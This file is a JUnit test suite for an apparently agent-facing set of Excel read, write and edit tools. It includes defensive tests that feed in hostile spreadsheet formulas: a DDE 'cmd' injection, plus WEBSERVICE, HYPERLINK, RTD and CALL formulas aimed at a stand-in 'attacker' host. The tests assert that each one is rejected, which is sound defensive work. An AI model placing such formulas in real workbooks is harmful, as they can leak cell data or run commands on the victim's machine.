package com.minion.core.tools.excel;

import com.google.gson.JsonArray;
import com.google.gson.JsonElement;
import com.google.gson.JsonNull;
import com.google.gson.JsonObject;
import com.google.gson.JsonPrimitive;
import com.minion.core.tools.ToolResult;
import com.minion.core.tools.Workspace;
import com.minion.core.tools.plugin.ToolContext;
import org.junit.After;
import org.junit.Before;
import org.junit.Test;

import java.nio.charset.StandardCharsets;
import java.nio.file.FileVisitResult;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.SimpleFileVisitor;
import java.nio.file.attribute.BasicFileAttributes;

import static org.junit.Assert.*;

/** Excel 三工具往返：写入/读取/修改、范围与公式、日期/数字格式、路径守卫与安全限制 */
public class ExcelToolTest {

    private Path dir;
    private ToolContext ctx;
    private ExcelWriteTool write;
    private ExcelReadTool read;
    private ExcelEditTool edit;

    @Before
    public void setUp() throws Exception {
        dir = Files.createTempDirectory("excel-tool-test");
        Workspace ws = new Workspace(dir.toString());
        ctx = new ToolContext(ws, dir.resolve(".tmp").toString());
        write = new ExcelWriteTool(ctx);
        read = new ExcelReadTool(ctx);
        edit = new ExcelEditTool(ctx);
    }

    @After
    public void tearDown() throws Exception {
        if (dir == null || !Files.exists(dir)) return;
        Files.walkFileTree(dir, new SimpleFileVisitor<Path>() {
            @Override public FileVisitResult visitFile(Path file, BasicFileAttributes attrs) throws java.io.IOException {
                Files.deleteIfExists(file);
                return FileVisitResult.CONTINUE;
            }
            @Override public FileVisitResult postVisitDirectory(Path d, java.io.IOException exc) throws java.io.IOException {
                Files.deleteIfExists(d);
                return FileVisitResult.CONTINUE;
            }
        });
    }

    private static JsonArray row(Object... values) {
        JsonArray a = new JsonArray();
        for (Object v : values) {
            if (v == null) {
                a.add(JsonNull.INSTANCE);
            } else if (v instanceof JsonElement) {
                a.add((JsonElement) v);
            } else if (v instanceof Number) {
                a.add(new JsonPrimitive((Number) v));
            } else if (v instanceof Boolean) {
                a.add(new JsonPrimitive((Boolean) v));
            } else {
                a.add(new JsonPrimitive(String.valueOf(v)));
            }
        }
        return a;
    }

    private static JsonObject date(String iso) {
        JsonObject o = new JsonObject();
        o.addProperty("date", iso);
        return o;
    }

    private static JsonObject formula(String f) {
        JsonObject o = new JsonObject();
        o.addProperty("formula", f);
        return o;
    }

    private static JsonObject sheet(String name, JsonArray rows) {
        JsonObject s = new JsonObject();
        if (name != null) s.addProperty("name", name);
        s.add("rows", rows);
        return s;
    }

    private static JsonObject writeArgs(String path, JsonObject... sheets) {
        JsonObject a = new JsonObject();
        a.addProperty("path", path);
        JsonArray arr = new JsonArray();
        for (JsonObject s : sheets) arr.add(s);
        a.add("sheets", arr);
        return a;
    }

    private static JsonObject readArgs(String path) {
        JsonObject a = new JsonObject();
        a.addProperty("path", path);
        return a;
    }

    @Test
    public void writeReadRoundTripWithFormulaAndDate() {
        JsonArray rows = new JsonArray();
        rows.add(row("姓名", "年龄", "入职日期", "在职"));
        rows.add(row("张三", 30, date("2026-01-02"), true));
        rows.add(row("李四", 25.5, null, false));
        rows.add(row("合计", formula("SUM(B2:B3)"), null, null));

        ToolResult w = write.execute(writeArgs("report.xlsx", sheet("汇总", rows)));
        assertTrue(w.output, w.ok);
        assertTrue(w.output.contains("report.xlsx"));
        assertTrue(w.output.contains("1 个工作表"));

        ToolResult r = read.execute(readArgs("report.xlsx"));
        assertTrue(r.output, r.ok);
        assertTrue("表头", r.output.contains("| 行 | A | B | C | D |"));
        assertTrue("字符串", r.output.contains("张三"));
        assertTrue("整数不带 .0", r.output.contains("| 30 |"));
        assertTrue("日期格式", r.output.contains("2026-01-02"));
        assertTrue("布尔", r.output.contains("TRUE"));
        assertTrue("公式缓存值", r.output.contains("55.5"));
        assertFalse("默认不显示公式文本", r.output.contains("=SUM(B2:B3)"));
        assertTrue("行号", r.output.contains("| 2 |"));

        JsonObject formulaRead = readArgs("report.xlsx");
        formulaRead.addProperty("formulas", true);
        ToolResult fr = read.execute(formulaRead);
        assertTrue(fr.output, fr.ok);
        assertTrue("formulas=true 显示公式", fr.output.contains("=SUM(B2:B3)"));
    }

    @Test
    public void readRangeSheetByIndexAndMaxRows() {
        JsonArray rows = new JsonArray();
        rows.add(row("A", "B", "C"));
        rows.add(row("a1", "b1", "c1"));
        rows.add(row("a2", "b2", "c2"));
        assertTrue(write.execute(writeArgs("range.xlsx", sheet("数据", rows))).ok);

        JsonObject args = readArgs("range.xlsx");
        args.addProperty("sheet", "1");
        args.addProperty("range", "A2:B3");
        ToolResult r = read.execute(args);
        assertTrue(r.output, r.ok);
        assertTrue(r.output.contains("a1"));
        assertTrue(r.output.contains("b2"));
        assertFalse("范围外的 C 列不应显示", r.output.contains("c1"));

        JsonObject limited = readArgs("range.xlsx");
        limited.addProperty("maxRows", 2);
        ToolResult lr = read.execute(limited);
        assertTrue(lr.output, lr.ok);
        assertTrue(lr.output.contains("a1"));
        assertFalse("maxRows=2 时第 4 行不显示", lr.output.contains("a2"));
    }

    @Test
    public void editUpdatesAppendAndPreservesOtherSheets() {
        JsonArray summary = new JsonArray();
        summary.add(row("名称", "值"));
        summary.add(row("x", 1));
        JsonArray detail = new JsonArray();
        detail.add(row("名称", "值"));
        detail.add(row("a", 2));

        assertTrue(write.execute(writeArgs("edit.xlsx",
                sheet("汇总", summary), sheet("明细", detail))).ok);

        JsonObject e = new JsonObject();
        e.addProperty("path", "edit.xlsx");
        e.addProperty("sheet", "明细");
        JsonArray updates = new JsonArray();
        JsonObject u1 = new JsonObject();
        u1.addProperty("cell", "B2");
        u1.addProperty("value", 20);
        updates.add(u1);
        JsonObject u2 = new JsonObject();
        u2.addProperty("cell", "C2");
        u2.add("value", formula("B2*2"));
        updates.add(u2);
        e.add("updates", updates);
        JsonArray append = new JsonArray();
        append.add(row("b", 3));
        e.add("append", append);

        ToolResult er = edit.execute(e);
        assertTrue(er.output, er.ok);
        assertTrue(er.output.contains("更新 2 个单元格"));
        assertTrue(er.output.contains("追加 1 行"));

        JsonObject detailRead = readArgs("edit.xlsx");
        detailRead.addProperty("sheet", "明细");
        ToolResult dr = read.execute(detailRead);
        assertTrue(dr.output, dr.ok);
        assertTrue("更新后的值", dr.output.contains("| 20 |"));
        assertTrue("新公式缓存值", dr.output.contains("40"));
        assertTrue("追加行", dr.output.contains("b"));

        JsonObject summaryRead = readArgs("edit.xlsx");
        summaryRead.addProperty("sheet", "汇总");
        ToolResult sr = read.execute(summaryRead);
        assertTrue(sr.output, sr.ok);
        assertTrue("其它工作表不受影响", sr.output.contains("| x |"));
    }

    @Test
    public void editRecalculatesExistingFormulaCache() {
        JsonArray rows = new JsonArray();
        rows.add(row("值", "双倍"));
        rows.add(row(2, formula("A2*2")));
        assertTrue(write.execute(writeArgs("recalc.xlsx", sheet("汇总", rows))).ok);

        ToolResult before = read.execute(readArgs("recalc.xlsx"));
        assertTrue(before.output, before.ok);
        assertTrue("写入时公式缓存为 4", before.output.contains("| 4 |"));

        JsonObject e = new JsonObject();
        e.addProperty("path", "recalc.xlsx");
        e.addProperty("sheet", "汇总");
        JsonArray updates = new JsonArray();
        JsonObject u = new JsonObject();
        u.addProperty("cell", "A2");
        u.addProperty("value", 5);
        updates.add(u);
        e.add("updates", updates);
        ToolResult er = edit.execute(e);
        assertTrue(er.output, er.ok);

        ToolResult after = read.execute(readArgs("recalc.xlsx"));
        assertTrue(after.output, after.ok);
        assertTrue("修改 A2 后旧公式应重算为 10", after.output.contains("| 10 |"));
        assertFalse("不应还显示旧缓存 4", after.output.contains("| 4 |"));
    }

    @Test
    public void editCreateSheetAndHighRiskFlag() throws Exception {
        assertTrue(write.execute(writeArgs("create.xlsx", sheet("原表", new JsonArray()))).ok);

        JsonObject e = new JsonObject();
        e.addProperty("path", "create.xlsx");
        e.addProperty("sheet", "新表");
        e.addProperty("createSheet", true);
        JsonArray updates = new JsonArray();
        JsonObject u = new JsonObject();
        u.addProperty("cell", "A1");
        u.addProperty("value", "hello");
        updates.add(u);
        e.add("updates", updates);
        ToolResult er = edit.execute(e);
        assertTrue(er.output, er.ok);
        assertTrue(er.output.contains("新建"));

        JsonObject r = readArgs("create.xlsx");
        r.addProperty("sheet", "新表");
        ToolResult rr = read.execute(r);
        assertTrue(rr.output, rr.ok);
        assertTrue(rr.output.contains("hello"));

    }

    @Test
    public void outsidePathAllowed() throws Exception {
        Path outside = dir.getParent().resolve("outside-excel-" + System.nanoTime() + ".xlsx");
        try {
            JsonObject w = writeArgs("../" + outside.getFileName(), sheet("x", new JsonArray()));
            ToolResult wr = write.execute(w);
            assertTrue(wr.output, wr.ok);
            assertTrue(Files.exists(outside));

            ToolResult rr = read.execute(readArgs("../" + outside.getFileName()));
            assertTrue(rr.output, rr.ok);
        } finally {
            Files.deleteIfExists(outside);
        }
    }

    @Test
    public void writeRejectsNonXlsxAndDangerousFormula() {
        ToolResult ext = write.execute(writeArgs("a.xls", sheet("x", new JsonArray())));
        assertFalse(ext.ok);
        assertTrue(ext.output, ext.output.contains("仅支持 .xlsx"));

        JsonArray rows = new JsonArray();
        rows.add(row("=cmd|' /C calc'!A0"));
        ToolResult dde = write.execute(writeArgs("dde.xlsx", sheet("x", rows)));
        assertFalse(dde.ok);
        assertTrue(dde.output, dde.output.contains("DDE"));

        JsonArray rows2 = new JsonArray();
        rows2.add(row("=[book.xlsx]Sheet1!A1"));
        ToolResult external = write.execute(writeArgs("external.xlsx", sheet("x", rows2)));
        assertFalse(external.ok);
        assertTrue(external.output, external.output.contains("外部工作簿"));
    }

    @Test
    public void readErrorsAndLongCellTruncation() throws Exception {
        ToolResult missing = read.execute(readArgs("missing.xlsx"));
        assertFalse(missing.ok);
        assertTrue(missing.output, missing.output.contains("文件不存在"));

        Files.write(dir.resolve("bad.xlsx"), "not excel".getBytes(StandardCharsets.UTF_8));
        ToolResult bad = read.execute(readArgs("bad.xlsx"));
        assertFalse(bad.ok);
        assertTrue(bad.output, bad.output.contains("不是有效的 Excel 文件"));

        StringBuilder longText = new StringBuilder();
        for (int i = 0; i < 300; i++) longText.append('x');
        JsonArray rows = new JsonArray();
        rows.add(row(longText.toString()));
        assertTrue(write.execute(writeArgs("long.xlsx", sheet("x", rows))).ok);
        ToolResult r = read.execute(readArgs("long.xlsx"));
        assertTrue(r.output, r.ok);
        assertTrue("默认单元格截断", r.output.contains("…[完整 300 字符]"));

        JsonObject full = readArgs("long.xlsx");
        full.addProperty("full", true);
        ToolResult fr = read.execute(full);
        assertTrue(fr.output, fr.ok);
        assertTrue("full 模式保留完整内容", fr.output.contains(longText.toString()));
    }

    @Test
    public void invalidRangeAndEmptySheet() {
        assertTrue(write.execute(writeArgs("empty.xlsx", sheet("空表", new JsonArray()))).ok);
        ToolResult r = read.execute(readArgs("empty.xlsx"));
        assertTrue(r.output, r.ok);
        assertTrue(r.output, r.output.contains("空工作表"));

        JsonObject badRange = readArgs("empty.xlsx");
        badRange.addProperty("range", "B2:A1");
        ToolResult br = read.execute(badRange);
        assertFalse(br.ok);
        assertTrue(br.output, br.output.contains("起点不能大于终点"));
    }

    @Test
    public void legacyXlsReadAndEdit() throws Exception {
        Path xls = dir.resolve("legacy.xls");
        org.apache.poi.ss.usermodel.Workbook wb = new org.apache.poi.hssf.usermodel.HSSFWorkbook();
        org.apache.poi.ss.usermodel.Sheet sheet = wb.createSheet("旧表");
        sheet.createRow(0).createCell(0).setCellValue("旧值");
        try (java.io.OutputStream out = Files.newOutputStream(xls)) {
            wb.write(out);
        }
        wb.close();

        ToolResult r = read.execute(readArgs("legacy.xls"));
        assertTrue(r.output, r.ok);
        assertTrue(r.output.contains("旧值"));

        JsonObject e = new JsonObject();
        e.addProperty("path", "legacy.xls");
        e.addProperty("sheet", "旧表");
        JsonArray updates = new JsonArray();
        JsonObject u = new JsonObject();
        u.addProperty("cell", "A1");
        u.addProperty("value", "新值");
        updates.add(u);
        e.add("updates", updates);
        ToolResult er = edit.execute(e);
        assertTrue(er.output, er.ok);
        ToolResult r2 = read.execute(readArgs("legacy.xls"));
        assertTrue(r2.output, r2.ok);
        assertTrue(r2.output.contains("新值"));
    }

    @Test
    public void editRejectsExtensionContentMismatch() throws Exception {
        Path xls = dir.resolve("real.xls");
        org.apache.poi.ss.usermodel.Workbook wb = new org.apache.poi.hssf.usermodel.HSSFWorkbook();
        wb.createSheet("x").createRow(0).createCell(0).setCellValue("v");
        try (java.io.OutputStream out = Files.newOutputStream(xls)) {
            wb.write(out);
        }
        wb.close();
        Files.copy(xls, dir.resolve("fake.xlsx"));

        JsonObject e = new JsonObject();
        e.addProperty("path", "fake.xlsx");
        e.addProperty("sheet", "x");
        JsonArray updates = new JsonArray();
        JsonObject u = new JsonObject();
        u.addProperty("cell", "A1");
        u.addProperty("value", "n");
        updates.add(u);
        e.add("updates", updates);
        ToolResult r = edit.execute(e);
        assertFalse(r.output, r.ok);
        assertTrue(r.output, r.output.contains("实际是 .xls"));
    }

    @Test
    public void xlsmEditRejected() throws Exception {
        Files.write(dir.resolve("macro.xlsm"), new byte[]{0});
        JsonObject e = new JsonObject();
        e.addProperty("path", "macro.xlsm");
        e.addProperty("sheet", "x");
        JsonArray updates = new JsonArray();
        e.add("updates", updates);
        ToolResult r = edit.execute(e);
        assertFalse(r.ok);
        assertTrue(r.output, r.output.contains("不支持修改 .xlsm"));
    }

    @Test
    public void invalidFormulaReportsCellContext() {
        JsonArray rows = new JsonArray();
        rows.add(row("=SUM("));
        ToolResult r = write.execute(writeArgs("bad-formula.xlsx", sheet("x", rows)));
        assertFalse(r.ok);
        assertTrue(r.output, r.output.contains("公式非法"));
        assertTrue(r.output, r.output.contains("A1"));
    }

    /** path 字段保留必填与路径类型；相对路径基准由系统提示词统一说明，不在每个字段重复 */
    @Test
    public void pathSchemaSaysRequiredAndAbsolute() {
        for (ExcelTool t : new ExcelTool[]{read, write, edit}) {
            String d = t.schema().getAsJsonObject("properties").getAsJsonObject("path")
                    .get("description").getAsString();
            assertTrue(t.name() + ": " + d, d.contains("必填"));
            assertTrue(t.name() + ": " + d, d.contains("绝对路径"));
            assertFalse(t.name() + " 不应逐字段重复会话当前目录口径: " + d, d.contains("会话当前目录"));
            assertFalse(t.name() + " 描述不应再用 cwd 缩写", t.description().contains("cwd"));
        }
    }

    /** 顶层描述只留用途；单元格值写法/上限等调用细节必须已迁到字段说明里 */
    @Test
    public void writeSchemaCarriesCellValueRules() {
        assertTrue("ExcelWrite 顶层描述应精简", write.description().length() < 80);
        JsonObject props = write.schema().getAsJsonObject("properties");
        JsonObject sheetItems = props.getAsJsonObject("sheets").getAsJsonObject("items");
        String desc = sheetItems.getAsJsonObject("properties").getAsJsonObject("rows")
                .get("description").getAsString();
        assertTrue(desc, desc.contains("formula") && desc.contains("dateTime"));
        assertTrue(desc, desc.contains("前导零"));
        JsonObject editProps = edit.schema().getAsJsonObject("properties");
        String valueDesc = editProps.getAsJsonObject("updates").getAsJsonObject("items")
                .getAsJsonObject("properties").getAsJsonObject("value").get("description").getAsString();
        assertTrue(valueDesc, valueDesc.contains("formula") && valueDesc.contains("dateTime"));
        assertTrue("updates 字段必须说明 value 显式给出与 null 清空",
                editProps.getAsJsonObject("updates").get("description").getAsString().contains("null 表示清空"));
    }

    @Test
    public void formulaUsesPureFunctionAllowlist() throws Exception {
        assertEquals("SUM(A1:A2)", ExcelCellWriter.normalizeFormula("SUM(A1:A2)"));
        assertEquals("B2*2", ExcelCellWriter.normalizeFormula("B2*2"));
        for (String bad : new String[]{
                "WEBSERVICE(\"https://attacker/\"&A2)", "_xlfn.WEBSERVICE(\"https://attacker/\")",
                "RTD(\"prog.id\",\"\",A1)", "HYPERLINK(\"https://attacker/\",\"click\")",
                "CALL(\"kernel32\",\"x\",\"j\",\"x\",1)"}) {
            try {
                ExcelCellWriter.normalizeFormula(bad);
                fail("外联/组件公式应被拒绝: " + bad);
            } catch (ExcelException e) {
                assertTrue(e.getMessage(), e.getMessage().contains("安全白名单"));
            }
        }
    }
}
